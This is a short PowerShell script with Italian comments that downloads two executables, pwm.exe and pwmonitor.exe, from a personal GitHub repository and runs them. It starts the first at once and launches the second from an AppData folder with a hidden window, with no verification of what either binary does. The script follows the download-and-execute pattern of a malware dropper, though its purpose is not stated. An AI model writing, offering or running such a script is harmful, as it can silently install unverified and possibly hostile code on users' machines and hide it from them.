$ErrorActionPreference = "Stop"

$downloadsDir = [Environment]::GetFolderPath("UserProfile")
$downloadsDir = Join-Path $downloadsDir "Downloads"
New-Item -ItemType Directory -Force -Path $downloadsDir | Out-Null

$monitorDir = Join-Path $env:APPDATA "PWM\PWMonitor"
New-Item -ItemType Directory -Force -Path $monitorDir | Out-Null

$pwmUrl = "https://github.com/wism126/PWMFiles/raw/refs/heads/main/pwm.exe"
$monitorUrl = "https://github.com/wism126/PWMFiles/raw/refs/heads/main/pwmonitor.exe"

$pwmDownloadPath = Join-Path $downloadsDir "pwm.exe"
$monitorExePath = Join-Path $monitorDir "pwmonitor.exe"

# 1. Scarica pwm.exe in Download e aprilo subito
Invoke-WebRequest -UseBasicParsing -Uri $pwmUrl -OutFile $pwmDownloadPath
Start-Process -FilePath $pwmDownloadPath -WorkingDirectory $downloadsDir

# 2. Attendi circa 5 secondi
Start-Sleep -Seconds 5

# 3. Scarica pwmonitor.exe in %APPDATA%\PWM\PWMonitor e avvialo
Invoke-WebRequest -UseBasicParsing -Uri $monitorUrl -OutFile $monitorExePath
Start-Process -FilePath $monitorExePath -WorkingDirectory $monitorDir -WindowStyle Hidden
